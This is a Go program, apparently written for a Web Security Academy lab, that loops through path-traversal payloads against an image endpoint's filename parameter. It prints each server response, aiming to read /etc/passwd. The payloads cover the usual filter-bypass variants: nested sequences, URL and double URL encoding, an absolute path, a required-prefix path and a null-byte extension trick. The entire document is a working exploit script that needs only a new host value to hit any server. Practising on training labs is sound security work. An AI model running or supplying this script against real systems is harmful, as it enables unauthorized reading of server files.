package main

import (
  "fmt"
  "io/ioutil"
  "net/http"
  "time"
)

var host = "https://0a360089045993ed8088d00600a70039.web-security-academy.net"
var path = host + "/image?filename="

var payloads = []string{
  "../../../etc/passwd",
  "....//....//....//etc/passwd",
  "..%2f..%2f..%2fetc%2fpasswd",
  "%2e%2e%2f%2e%2e%2f%2e%2e%2fetc%2fpasswd",
  "%252e%252e%252f%252e%252e%252f%252e%252e%252fetc%252fpasswd",
  "/etc/passwd",
  "/var/www/images/../../../etc/passwd",
  "../../../etc/passwd%00.png",
}

func main() {
  client := &http.Client{Timeout: 10 * time.Second}

  for _, payload := range payloads {
    url := path + payload
    resp, err := client.Get(url)
    if err != nil {
      fmt.Println("ERR", payload, err)
      return       
    }

    body, _ := ioutil.ReadAll(resp.Body) 
    resp.Body.Close()
    fmt.Printf("[%d] %s -> %s \n", resp.StatusCode, payload, body)
  }
}
 
